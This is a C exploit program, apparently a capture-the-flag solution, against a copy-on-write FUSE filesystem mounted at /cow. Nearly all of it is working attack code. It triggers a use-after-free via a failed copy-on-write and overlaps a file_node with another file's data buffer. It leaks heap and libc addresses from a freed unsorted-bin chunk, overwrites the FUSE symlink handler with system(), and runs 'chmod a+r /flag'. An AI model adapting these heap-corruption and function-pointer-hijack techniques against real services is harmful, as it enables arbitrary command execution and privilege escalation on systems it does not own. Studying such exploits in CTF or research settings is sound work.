#include <stdio.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/stat.h>

const char* linkfile = "/cow/link";
const char* targetfile = "/cow/not_flag";
const char* newfile = "/cow/newfile";

/*
struct file_node {
    unsigned long cnt;
    vector<char> file_data;
};

vector<T> is typically implemented with three pointers:
- A pointer to the beginning of the allocated storage.
- A pointer to the end of the used storage.
- A pointer to the end of the allocated storage.
This means that the size of vector<char> is 24 bytes on a 64-bit
*/

typedef struct {
    unsigned long cnt;
    void* file_data_start;
    void* file_data_end;
    void* file_data_capacity_end;
} file_node;

// to avoid the cache of kernel, must open and close the file each time
void leak(file_node* fn) {
    int newfd = open(newfile, O_RDONLY);
    pread(newfd, fn, sizeof(file_node), 0);
    close(newfd);
}

void overwrite(file_node* fn) {
    int newfd = open(newfile, O_RDWR);
    pwrite(newfd, fn, sizeof(file_node), 0);
    close(newfd);
}

int main() {
    // get the file node first
    creat(newfile, 0666);
    // add the reference count
    link(targetfile, linkfile);
    int lnfd = open(linkfile, O_RDWR);
    // copy on write failed happens here
    pwrite(lnfd, "", 1, 0x10000000000000ull);
    // get a UAF trunk, as the linkfile's file_node(size: 0x20)
    unlink(targetfile);
    // alloc the trunk as newfile's data buffer(size: 0x20), and fill it with a feat controlled data
    file_node fn = {1, 0, 0, 0};
    overwrite(&fn);
    // make alifs to fill the file_node's vector<char> members
    pwrite(lnfd, "", 1, 0);
    leak(&fn);
    void* first_chunk = fn.file_data_start;

    // alloc an unsorted bin chunk
    pwrite(lnfd, "", 1, 0x410);
    leak(&fn);
    // free the unsorted bin chunk
    pwrite(lnfd, "", 1, 0x1000);
    overwrite(&fn);
    // leak libc address from the freed unsorted bin chunk
    pread(lnfd, &fn, sizeof(fn), 0);
    void* libc_addr = fn.file_data_start;
    printf("leaked libc addr: 0x%llx\n", fn.file_data_start);

    // overwrite the fuse_op "symlink" to system
    int fuse_op_offset = 0x128f0;
    int first_chunk_offset = 0x12350;
    int main_arena_offset = 0x209f10;
    int system_offset = 0x53b00;
    printf("heap base: 0x%llx\n", (unsigned long)first_chunk - first_chunk_offset);
    void* fuse_op = first_chunk - first_chunk_offset + fuse_op_offset;
    printf("fuse_op addr: 0x%llx\n", fuse_op);
    fn = (file_node){1, fuse_op, fuse_op+sizeof(file_node), fuse_op+sizeof(file_node)};
    overwrite(&fn);
    void* system = libc_addr - main_arena_offset + system_offset;
    printf("libc base: 0x%llx\n", (unsigned long)libc_addr - main_arena_offset);
    printf("system addr: 0x%llx\n", system);
    fn.cnt = (unsigned long)system;
    int ret = pwrite(lnfd, &system, 8, 0);
    close(lnfd);
    ret = symlink("chmod a+r /flag","/cow/x");
    printf("symlink ret %d\n", ret);
}